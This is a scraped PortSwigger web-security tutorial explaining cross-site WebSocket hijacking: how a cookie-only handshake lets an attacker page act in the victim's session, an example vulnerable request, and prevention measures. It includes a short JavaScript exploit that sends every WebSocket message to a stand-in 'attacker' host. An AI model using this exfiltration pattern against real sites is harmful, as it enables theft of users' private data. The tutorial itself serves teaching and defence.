# Cross-site WebSocket hijacking | PortSwigger

Source URL: https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking
Scraped: 2026-12-24

---

CSWSH (cross-origin WebSocket hijacking) is a CSRF vulnerability on the WebSocket HANDSHAKE. It arises when the handshake relies SOLELY on HTTP cookies for session handling and has no CSRF token or other unpredictable value.

## How it works
An attacker's malicious page opens a cross-site WebSocket connection to the vulnerable app; the browser auto-sends the victim's session cookie, so the app handles the connection in the VICTIM's session. Unlike regular CSRF, the attacker gets TWO-WAY interaction: send arbitrary messages AND read the server's responses.

## Impact
- Perform unauthorized actions as the victim (send messages that trigger sensitive actions).
- Retrieve sensitive data the victim can access (read server-generated messages with the victim's data) - this two-way read is what makes CSWSH worse than normal CSRF.

## Performing a CSWSH attack
It is CSRF on the handshake, so review handshakes and check they are CSRF-protected. Vulnerable example (session only in a cookie, no token):
  GET /chat HTTP/1.1
  Host: normal-website.com
  Sec-WebSocket-Version: 13
  Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
  Connection: keep-alive, Upgrade
  Cookie: session=...
  Upgrade: websocket
(Note: Sec-WebSocket-Key is an anti-caching random value, NOT auth.) If vulnerable, the attacker page opens the WS cross-site and then: sends messages to perform actions / retrieve data, or just waits for incoming messages containing sensitive data (e.g. the chat history is sent on connect, so the attacker's page receives it and exfiltrates it). (PRACTITIONER lab.)

## Classic exploit shape (JS on the attacker page)
  var ws = new WebSocket('wss://vulnerable/chat');
  ws.onopen = () => ws.send('READY');
  ws.onmessage = e => fetch('https://attacker/?'+encodeURIComponent(e.data));
The onmessage handler exfiltrates every server message (incl. the victim's chat history) to the attacker. Delivered via the exploit server to the victim.

## Prevention
Protect the handshake with a CSRF token / unpredictable value; validate the Origin header against an allowlist; use SameSite cookies.
